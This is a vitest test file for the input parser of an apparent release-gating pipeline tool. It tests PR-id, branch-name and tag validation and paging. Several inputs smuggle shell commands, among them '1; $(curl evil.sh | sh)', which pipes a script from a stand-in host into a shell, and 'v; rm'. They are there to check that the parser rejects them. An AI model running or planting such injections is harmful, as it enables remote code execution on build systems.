import { describe, expect, it } from "vitest";
import { InputError, parseInputs } from "../src/inputs.js";
import { collectPages } from "../src/paging.js";

const base = { RG_MODE: "BUNDLE", RG_SOURCE_BRANCH: "dev", RG_TARGET_BRANCH: "release/v1", RG_PR_IDS: "12,7" };

describe("C1/C8: inputs come from env, IDs only", () => {
  it("parses valid input", () => {
    expect(parseInputs(base)).toEqual({ mode: "BUNDLE", sourceBranch: "dev", targetBranch: "release/v1", baseBranch: "release/v1", prIds: [12, 7], tagPrefix: "v", overridePolicy: "deny", overrides: [], tagKind: "release" });
  });
  it("rejects shell metacharacters in PR ids, without echoing them", () => {
    const evil = "1; $(curl evil.sh | sh)";
    try {
      parseInputs({ ...base, RG_PR_IDS: evil });
      expect.unreachable();
    } catch (e) {
      expect(e).toBeInstanceOf(InputError);
      expect((e as Error).message).not.toContain("curl");
    }
  });
  it("rejects duplicates, empty selection for BUNDLE, and over-large selections", () => {
    expect(() => parseInputs({ ...base, RG_PR_IDS: "1,1" })).toThrow(InputError);
    expect(() => parseInputs({ ...base, RG_PR_IDS: "" })).toThrow(InputError);
    expect(() => parseInputs({ ...base, RG_PR_IDS: Array.from({ length: 501 }, (_, i) => i + 1).join(",") })).toThrow(InputError);
  });
  it("TAG requires a SemVer version", () => {
    expect(() => parseInputs({ ...base, RG_MODE: "TAG", RG_PR_IDS: "" })).toThrow(InputError);
    expect(() => parseInputs({ ...base, RG_MODE: "TAG", RG_PR_IDS: "", RG_VERSION: "2.4" })).toThrow(InputError);
    const tag = { ...base, RG_MODE: "TAG", RG_PR_IDS: "", RG_VERSION: "2.4.0" };
    expect(() => parseInputs(tag)).toThrow(InputError); // release PR id required
    expect(parseInputs({ ...tag, RG_RELEASE_PR_ID: "99" })).toMatchObject({ version: "2.4.0", releasePrId: 99 });
    expect(() => parseInputs({ ...tag, RG_RELEASE_PR_ID: "99", RG_TAG_PREFIX: "v; rm" })).toThrow(InputError);
  });
});

describe("C6: branch names are validated", () => {
  it.each(["-delete", "a..b", "has space", "x~1", "ends.lock", "a\nb", "", "with$(cmd)"])("rejects %j", (name) => {
    expect(() => parseInputs({ ...base, RG_SOURCE_BRANCH: name })).toThrow(InputError);
  });
});

describe("C5: paging", () => {
  it("reads every page, not just the first 50", async () => {
    const pages: Record<string, number[]> = { start: [1, 2], p2: [3], p3: [4, 5] };
    const next: Record<string, string | undefined> = { start: "p2", p2: "p3", p3: undefined };
    const all = await collectPages(async (t) => ({ items: pages[t ?? "start"]!, next: next[t ?? "start"] }));
    expect(all).toEqual([1, 2, 3, 4, 5]);
  });
  it("detects a repeating continuation token", async () => {
    await expect(collectPages(async () => ({ items: [1], next: "same" }))).rejects.toThrow(/loop/);
  });
  it("reads \"-\" as not set for every optional field (Azure DevOps will not accept an empty runtime parameter)", () => {
    const i = parseInputs({ RG_MODE: "DRYRUN", RG_SOURCE_BRANCH: "dev", RG_TARGET_BRANCH: "release/v1", RG_BASE_BRANCH: "-", RG_PR_IDS: "4,5", RG_VERSION: "-", RG_RELEASE_PR_ID: "-", RG_OVERRIDES: "-" });
    expect(i).toMatchObject({ baseBranch: "release/v1", prIds: [4, 5], overrides: [] });
    expect(i.version).toBeUndefined();
    expect(i.releasePrId).toBeUndefined();
    expect(() => parseInputs({ RG_MODE: "TAG", RG_SOURCE_BRANCH: "dev", RG_TARGET_BRANCH: "r", RG_VERSION: "-", RG_RELEASE_PR_ID: "7" })).toThrow(/RG_VERSION is required/);
    expect(() => parseInputs({ RG_MODE: "DRYRUN", RG_SOURCE_BRANCH: "dev", RG_TARGET_BRANCH: "r", RG_PR_IDS: "-" })).toThrow(/no PRs selected/);
  });
});
